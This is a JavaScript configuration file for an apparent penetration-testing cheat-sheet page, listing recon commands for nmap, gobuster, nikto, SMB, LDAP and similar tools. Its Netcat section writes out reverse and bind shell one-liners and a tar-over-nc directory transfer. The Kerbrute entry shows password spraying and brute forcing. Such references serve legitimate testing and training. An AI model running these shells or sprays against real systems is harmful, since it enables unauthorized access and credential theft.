const toolsReconConfig = {
  "background": "../assets/images/atlantis.png",
  "tools":
  [
    {
      "id": "nmap",
      "name": "nmap",
      "desc": "Full scan + service detection",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[NSE vuln] — nmap --script vuln <IP>",
        "[Full + version] — nmap -p- -sV <IP>",
        "[Top ports] — nmap --top-ports 10 <IP>",
        "[Top 100 port] — nmap -F <IP>",
        "[Port unique] — nmap -p 443 <IP>",
        {
          "c": "---- Others -----"
        },
        "[Scan simple] — nmap <IP>",
        "[Scan complet] — nmap -p- <IP>",
        "[Version scan] — nmap -sV <IP>",
        "[OS detection] — nmap -O <IP>",
        "[Aggressive scan] — nmap -A <IP>",
        "[SYN scan] — nmap -sS <IP>",
        "[UDP scan] — nmap -sU <IP>",
        "[Port range] — nmap -p 1-1000 <IP>",
        "[Network scan] — nmap -sn 192.168.1.0/24",
        "[Ping sweep] — nmap -sn <network>/24",
        "[No ping] — nmap -Pn <IP>",
        "[SSH scripts] — nmap -p 22 --script ssh* <IP>",
        "[HTTP scripts] — nmap -p 80,443 --script http* <IP>",
        "[Output file] — nmap -oN scan.txt <IP>",
        {
          "c": "--- Rate / Speed ---"
        },
        "[0 Paranoid; 1 Sneaky; 2 Polite; 3 Normal; 4 Aggressive; 5 insane] — nmap -T [0-5]",
        "[rate | probe | parallelism] --max-rate 50 | --min-rate 15 | --min-parallelism 100",
        {
          "c": "---- TYPE OF SCAN -----"
        },
        "[TCP+UDP (root)] — nmap -sS -sU <IP>",
        "[TCP+UDP] — nmap -sT <IP>"
      ]
    },
    {
      "id": "gobuster",
      "name": "Gobuster",
      "desc": "Brute-force directories, DNS, vhosts",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Dir scan] — gobuster dir -u <URL> -w <wordlist>",
        "[Dir scan (extensions)] — gobuster dir -u <URL> -w <wordlist> -x php,txt,html",
        "[Dir scan (status filter)] — gobuster dir -u <URL> -w <wordlist> -s 200,204,301,302,307,403",
        "[Dir scan (no 404)] — gobuster dir -u <URL> -w <wordlist> -b 404",
        "[Vhost scan] — gobuster vhost -u <URL> -w <wordlist>",
        "[DNS scan] — gobuster dns -d <domain> -w <wordlist>",
        {
          "c": "---- Others -----"
        },
        "[Dir brute force] — gobuster dir -u <URL> -w <wordlist>",
        "[Recursive scan] — gobuster dir -u <URL> -w <wordlist> -r",
        "[Add headers] — gobuster dir -u <URL> -w <wordlist> -H \"Host: admin.local\"",
        "[Proxy] — gobuster dir -u <URL> -w <wordlist> --proxy http://127.0.0.1:8080",
        "[Timeout] — gobuster dir -u <URL> -w <wordlist> --timeout 10s",
        "[User-Agent] — gobuster dir -u <URL> -w <wordlist> -a \"Mozilla/5.0\"",
        {
          "c": "--- Rate / Speed ---"
        },
        "[Threads] — gobuster dir -u <URL> -w <wordlist> -t 50",
        "[Delay] — gobuster dir -u <URL> -w <wordlist> --delay 200ms",
        {
          "c": "---- Modes -----"
        },
        "[Mode DIR] — gobuster dir -u <URL> -w <wordlist>",
        "[Mode DNS] — gobuster dns -d <domain> -w <wordlist>",
        "[Mode VHOST] — gobuster vhost -u <URL> -w <wordlist>"
      ]
    },
    {
      "id": "nikto",
      "name": "Nikto",
      "desc": "Basic web vulnerability scanning",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Scan simple] — nikto -h <IP>",
        "[Port spécifique] — nikto -h <IP> -p 8080",
        "[HTTPS] — nikto -h <IP> -p 443 -ssl",
        "[Full scan] — nikto -h <IP> -p 80,443,8080",
        "[Display verbose] — nikto -h <IP> -Display V",
        {
          "c": "---- Useful Options -----"
        },
        "[Timeout] — nikto -h <IP> --timeout 10",
        "[User-Agent custom] — nikto -h <IP> -useragent \"Mozilla/5.0\"",
        "[Add header] — nikto -h <IP> -H \"Host: admin.local\"",
        "[No SSL check] — nikto -h <IP> -nossl",
        "[Follow redirects] — nikto -h <IP> -followredirects",
        {
          "c": "---- Tuning -----"
        },
        "[Tuning vuln only] — nikto -h <IP> -Tuning 1",
        "[Tuning interesting files] — nikto -h <IP> -Tuning 2",
        "[Tuning misconfig] — nikto -h <IP> -Tuning 3",
        "[Tuning all] — nikto -h <IP> -Tuning x",
        {
          "c": "---- Output -----"
        },
        "[Output TXT] — nikto -h <IP> -o scan.txt",
        "[Output HTML] — nikto -h <IP> -o report.html -Format htm",
        "[Output JSON] — nikto -h <IP> -o result.json -Format json",
        {
          "c": "---- Advanced -----"
        },
        "[Plugins list] — nikto -list-plugins",
        "[Scan with plugin] — nikto -h <IP> -Plugins apacheusers",
        "[Proxy] — nikto -h <IP> -useproxy http://127.0.0.1:8080",
        "[Cookie injection] — nikto -h <IP> -C \"sessionid=abc123\"",
        {
          "c": "---- Speed / Rate -----"
        },
        "[Delay] — nikto -h <IP> -delay 1",
        "[Max requests] — nikto -h <IP> -maxrequests 20",
        {
          "c": "----- \n      More Nikto cheat sheet for server\n    ----------------",
          "color": "red"
        },
        {
          "link": "Documentation nikto supplémentaire cheat sheet",
          "href": "../assets/cheatsheet/nikto_server.txt"
        }
      ]
    },
    {
      "id": "whatweb",
      "name": "WhatWeb",
      "desc": "Identify web technologies and frameworks",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Scan simple] — whatweb <URL>",
        "[Verbose] — whatweb -v <URL>",
        "[Aggressive] — whatweb -a 3 <URL>",
        "[Full fingerprint] — whatweb -a 4 <URL>",
        {
          "c": "---- Useful Options -----"
        },
        "[Add header] — whatweb -H \"Host: admin.local\" <URL>",
        "[User-Agent custom] — whatweb -U \"Mozilla/5.0\" <URL>",
        "[Proxy] — whatweb --proxy http://127.0.0.1:8080 <URL>",
        "[Timeout] — whatweb --timeout 10 <URL>",
        "[Follow redirects] — whatweb --follow-redirect=always <URL>",
        {
          "c": "---- Plugins -----"
        },
        "[List plugins] — whatweb --list-plugins",
        "[Enable plugin] — whatweb --plugin apache <URL>",
        "[Disable plugin] — whatweb --no-plugin cookies <URL>",
        {
          "c": "---- Output -----"
        },
        "[Output verbose] — whatweb -v <URL>",
        "[Output JSON] — whatweb --log-json=out.json <URL>",
        "[Output XML] — whatweb --log-xml=out.xml <URL>",
        "[Output TXT] — whatweb --log-verbose=scan.txt <URL>",
        {
          "c": "---- Speed / Rate -----"
        },
        "[Threads] — whatweb --threads 50 <URL>",
        "[Delay] — whatweb --delay 1 <URL>",
        {
          "c": "---- Advanced -----"
        },
        "[Scan multiple URLs] — whatweb -i urls.txt",
        "[Ignore SSL errors] — whatweb --no-errors <URL>",
        "[Fingerprint only] — whatweb --no-status <URL>"
      ]
    },
    {
      "id": "wappalyzer",
      "name": "Wappalyzer",
      "desc": "Browser extension for tech fingerprinting",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Extension navigateur] — Use Wappalyzer browser extension while browsing <IP>",
        "[CLI scan] — wappalyzer -u http://<IP>",
        {
          "c": "---- Options -----"
        },
        "[Sortie JSON] — wappalyzer -u http://<IP> --pretty",
        "[Plusieurs URLs] — wappalyzer -uc http://<IP>,http://<IP>:8080"
      ]
    },
    {
      "id": "netcat",
      "name": "Netcat",
      "desc": "Banner grabbing and raw TCP/UDP connections",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Listener simple] — nc -l -p 8080",
        "[Client simple] — nc <IP> 8080",
        "[Chat bidirectionnel] — nc -l -p 8080  (serveur) / nc <IP> 8080 (client)",
        {
          "c": "---- Reverse Shell -----"
        },
        "[Reverse shell bash] — bash -i >& /dev/tcp/<IP>/8080 0>&1",
        "[Reverse shell nc (GNU)] — nc <IP> 8080 -e /bin/bash",
        "[Reverse shell mkfifo] — mkfifo /tmp/f; nc <IP> 8080 < /tmp/f | /bin/bash > /tmp/f",
        {
          "c": "---- Bind Shell -----"
        },
        "[Bind shell nc (GNU)] — nc -l -p 8080 -e /bin/bash",
        "[Bind shell mkfifo] — rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | bash -i 2>&1 | nc -l -p 8080 > /tmp/f",
        {
          "c": "---- File Transfer -----"
        },
        "[Send file] — nc <IP> 9000 < file.txt",
        "[Receive file] — nc -l -p 9000 > file.txt",
        "[Send directory tar] — tar -cf - dir/ | nc <IP> 9000",
        "[Receive directory tar] — nc -l -p 9000 | tar -xf -",
        {
          "c": "---- Port Scanning -----"
        },
        "[Scan ports] — nc -z <IP> 1-1000",
        "[Scan verbose] — nc -zv <IP> 80 443 8080",
        {
          "c": "---- UDP -----"
        },
        "[UDP client] — nc -u <IP> 53",
        "[UDP listener] — nc -u -l -p 53",
        {
          "c": "---- Advanced -----"
        },
        "[Timeout] — nc -w 3 <IP> 8080",
        "[Keep alive] — nc -k -l -p 8080",
        "[Proxy connect] — nc -X connect -x 127.0.0.1:8080 <IP> 80",
        "[Hex dump] — nc <IP> 8080 | xxd",
        {
          "c": "---- Debug / Info -----"
        },
        "[Verbose] — nc -v <IP> 8080",
        "[Very verbose] — nc -vv <IP> 8080"
      ]
    },
    {
      "id": "tcpdump",
      "name": "tcpdump",
      "desc": "CLI packet capture on interfaces",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Interface par défaut] — tcpdump",
        "[Interface spécifique] — tcpdump -i eth0",
        "[Verbose] — tcpdump -v -i eth0",
        "[Very verbose] — tcpdump -vv -i eth0",
        "[Capture tout] — tcpdump -i any",
        {
          "c": "---- Filters -----"
        },
        "[IP source] — tcpdump src <IP>",
        "[IP destination] — tcpdump dst <IP>",
        "[Port spécifique] — tcpdump port 80",
        "[TCP seulement] — tcpdump tcp",
        "[UDP seulement] — tcpdump udp",
        "[Host] — tcpdump host <IP>",
        "[Net] — tcpdump net 192.168.1.0/24",
        "[Protocol ARP] — tcpdump arp",
        "[Protocol ICMP] — tcpdump icmp",
        {
          "c": "---- Advanced Filters -----"
        },
        "[HTTP GET] — tcpdump -A -i eth0 'tcp port 80 and (((ip[2:2] - ((ip[0]&0xf)<<2)) - ((tcp[12]&0xf0)>>2)) > 0)'",
        "[DNS] — tcpdump -i eth0 port 53",
        "[TLS handshake] — tcpdump -i eth0 port 443",
        "[Exclude host] — tcpdump -i eth0 not host <IP>",
        {
          "c": "---- Output -----"
        },
        "[Write pcap] — tcpdump -i eth0 -w capture.pcap",
        "[Read pcap] — tcpdump -r capture.pcap",
        "[Hex output] — tcpdump -XX -i eth0",
        "[ASCII output] — tcpdump -A -i eth0",
        {
          "c": "---- Performance -----"
        },
        "[Limit packets] — tcpdump -c 100 -i eth0",
        "[Snaplen] — tcpdump -s 0 -i eth0",
        "[No name resolution] — tcpdump -n -i eth0",
        "[Fast mode] — tcpdump -q -i eth0",
        {
          "c": "---- Useful -----"
        },
        "[Promiscuous off] — tcpdump -p -i eth0",
        "[Timestamp] — tcpdump -tttt -i eth0",
        "[Filter expression] — tcpdump -i eth0 'tcp and port 22'"
      ]
    },
    {
      "id": "dirb",
      "name": "Dirb",
      "desc": "Dirb enumeration",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Scan simple] — dirb http://<IP> <wordlist>",
        "[En arrière-plan] — dirb http://<IP> <wordlist> &",
        {
          "c": "---- Options -----"
        },
        "[Ignorer 404] — dirb http://<IP> <wordlist> -N 404",
        "[Silencieux] — dirb http://<IP> <wordlist> -S",
        "[Récursif] — dirb http://<IP> <wordlist> -r",
        "[Extensions] — dirb http://<IP> <wordlist> -X .php,.html"
      ]
    },
    {
      "id": "gbc",
      "name": "Gothamblood Crawler",
      "desc": "Custom recursive web content-discovery crawler",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Scan simple (wordlist auto : dirb/common.txt ou liste intégrée)] — gbc http://<IP>/",
        "[Run complet : extensions, threads, profondeur] — gbc https://<IP>/ -w <wordlist> -x php,txt,bak,old -t 40 -d 4",
        "[Démarrer plus profond dans l'arborescence] — gbc https://<IP>/app/api/",
        {
          "c": "---- Proxy / Auth -----"
        },
        "[Via Burp, ignorer le certificat] — gbc https://<IP>/ --proxy http://127.0.0.1:8080 -k",
        "[Authentifié, sauvegarde des résultats] — gbc http://<IP>/ -b \"session=abc123\" -H \"X-Api-Key: xxxx\" -o found.txt --json results.json",
        {
          "c": "---- Logs -----"
        },
        "[Fichier de log des énumérations] — gbc https://<IP>/ --logs",
        "[Afficher les logs] — gbc https://<IP>/ --showlogs",
        "[Vider les logs] — gbc https://<IP>/ --log-clear",
        {
          "c": "--- Rate / Speed ---"
        },
        "[Profondeur illimitée, doux (délai 100 ms/thread)] — gbc http://<IP>/ -d -1 --delay 0.1",
        {
          "c": "---- Advanced -----"
        },
        "[Filesystem local : ce que cette wordlist matcherait sur un webroot] — gbc file:///var/www/html/ -w <wordlist>"
      ]
    },
    {
      "id": "wireshark",
      "name": "Wireshark",
      "desc": "GUI packet analysis and filtering",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Lancer] — wireshark &",
        "[Capturer sur une interface] — wireshark -i eth0 -k",
        {
          "c": "---- Filtres utiles -----"
        },
        "[Filtrer un host] — host <IP>",
        "[Filtrer HTTP] — http",
        "[Filtrer un port] — tcp.port == 443",
        {
          "c": "---- CLI (tshark) -----"
        },
        "[Capture rapide] — tshark -i eth0 -c 100",
        "[Sauvegarder en fichier] — tshark -i eth0 -w capture.pcap"
      ]
    },
    {
      "id": "enum4linux",
      "name": "enum4linux",
      "desc": "Enumerate SMB shares and Windows info",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Scan complet] — enum4linux -a <IP>",
        {
          "c": "---- Options -----"
        },
        "[Users] — enum4linux -U <IP>",
        "[Shares] — enum4linux -S <IP>",
        "[OS info] — enum4linux -o <IP>",
        "[Password policy] — enum4linux -P <IP>",
        "[Groups] — enum4linux -G <IP>",
        {
          "c": "---- enum4linux-ng -----"
        },
        "[Scan complet (ng)] — enum4linux-ng -A <IP>",
        "[Sortie JSON] — enum4linux-ng -A <IP> -oJ report"
      ]
    },
    {
      "id": "smbclient",
      "name": "smbclient",
      "desc": "Access SMB shares from Linux",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Lister les partages] — smbclient -L //<IP>/ -U \"\"",
        "[Connexion anonyme] — smbclient //<IP>/<share> -N",
        "[Connexion avec user] — smbclient //<IP>/<share> -U user",
        "[Connexion avec mot de passe] — smbclient //<IP>/<share> -U user%password",
        {
          "c": "---- Navigation -----"
        },
        "[Lister fichiers] — ls",
        "[Changer de dossier] — cd [DIR]",
        "[Voir le chemin] — pwd",
        {
          "c": "---- Download / Upload -----"
        },
        "[Télécharger fichier] — get file.txt",
        "[Uploader fichier] — put file.txt",
        "[Télécharger dossier (recurse)] — recurse ON ; prompt OFF ; mget *",
        "[Uploader dossier] — recurse ON ; prompt OFF ; mput *",
        {
          "c": "---- Options utiles -----"
        },
        "[Mode verbose] — smbclient //<IP>/<share> -U user -d 3",
        "[Forcer SMB1] — smbclient //<IP>/<share> -U user --option='client min protocol=NT1'",
        "[Forcer SMB2] — smbclient //<IP>/<share> -U user --option='client max protocol=SMB2'",
        "[Spécifier port] — smbclient //<IP>/<share> -U user -p 445",
        {
          "c": "---- Auth / Security -----"
        },
        "[NTLM auth] — smbclient //<IP>/<share> -U user --option='client ntlmv2 auth=yes'",
        "[Connexion sans mot de passe] — smbclient //<IP>/<share> -U \"\" -N",
        "[Connexion avec hash NTLM] — smbclient //<IP>/<share> -U user --pw-nt-hash <hash>",
        {
          "c": "---- Mount (Linux) -----"
        },
        "[Mount SMB] — mount -t cifs //<IP>/<share> /mnt/smb -o user=user,password=pass",
        "[Mount anonyme] — mount -t cifs //<IP>/<share> /mnt/smb -o guest",
        {
          "c": "---- Debug -----"
        },
        "[Voir les options] — smbclient -h",
        "[Debug niveau 10] — smbclient //<IP>/<share> -U user -d 10"
      ]
    },
    {
      "id": "ldapsearch",
      "name": "ldapsearch",
      "desc": "Query LDAP/AD for users and objects",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Bind anonyme] — ldapsearch -x -H ldap://<IP> -b \"dc=domain,dc=com\"",
        "[Exemple DC nommé] — ldapsearch -x -H ldap://dc.target.com -b \"dc=target,dc=com\"",
        {
          "c": "---- Authentifié -----"
        },
        "[Bind avec creds] — ldapsearch -x -H ldap://<IP> -D \"user@domain.com\" -w password -b \"dc=domain,dc=com\"",
        "[Lister tous les users] — ldapsearch -x -H ldap://<IP> -D \"user@domain.com\" -w password -b \"dc=domain,dc=com\" \"(objectClass=user)\"",
        {
          "c": "---- Filtres utiles -----"
        },
        "[Comptes désactivés] — ldapsearch -x -H ldap://<IP> -b \"dc=domain,dc=com\" \"(userAccountControl:1.2.840.113556.1.4.803:=2)\"",
        "[Admin accounts] — ldapsearch -x -H ldap://<IP> -b \"dc=domain,dc=com\" \"(adminCount=1)\""
      ]
    },
    {
      "id": "kerbrute",
      "name": "Kerbrute",
      "desc": "Enumerate AD users via Kerberos",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[User enum] — kerbrute userenum -d <domain> users.txt",
        {
          "c": "---- Options -----"
        },
        "[Contre un DC précis] — kerbrute userenum -d <domain> --dc <IP> users.txt",
        "[Password spray] — kerbrute passwordspray -d <domain> users.txt Summer2024",
        "[Bruteforce un seul user] — kerbrute bruteuser -d <domain> passwords.txt user"
      ]
    },
    {
      "id": "passivecmd",
      "name": "Passive recon",
      "desc": "Passive reconnaissance",
      "lines": [
        "whois | whoxy.com",
        "curl -s https://rdap.verisign.com/com/v1/domain/tryhackme.com | jq .",
        "Search for certificates | Job post | Linkedin | Facebook ..",
        "Shodan | GitHub",
        {
          "c": "----- (A, AAAA, CNAME, MX, SOA, TXT) -----"
        },
        "dig @1.1.1.1 tryhackme.com",
        "nslookup -type=A tryhackme.com 1.1.1.1",
        {
          "c": "----- Website -----"
        },
        "https://dnsdumpster.com",
        "https://google.ca",
        "https://www.shodan.io"
      ]
    },
    {
      "id": "common-misconfig",
      "name": "Misconfiguration",
      "desc": "Common misconfig",
      "danger": true,
      "lines": [
        {
          "pre": "Header                      What It Protects Against                                           Example Value\n--------------------------------------------------------------------------------------------------------------\nX-Frame-Options             Clickjacking (prevents iframe embedding)                           DENY or SAMEORIGIN\nX-Content-Type-Options      MIME sniffing (prevents browser from guessing content types)       nosniff\nContent-Security-Policy     Restricts where scripts, styles, and resources can load from       default-src 'self'\nReferrer-Policy             Controls what is sent in the Referer header                        no-referrer or strict-origin\nStrict-Transport-Security   Forces HTTPS for future requests (HTTPS only)                      max-age=31536000\n      "
        }
      ]
    }
  ]
};
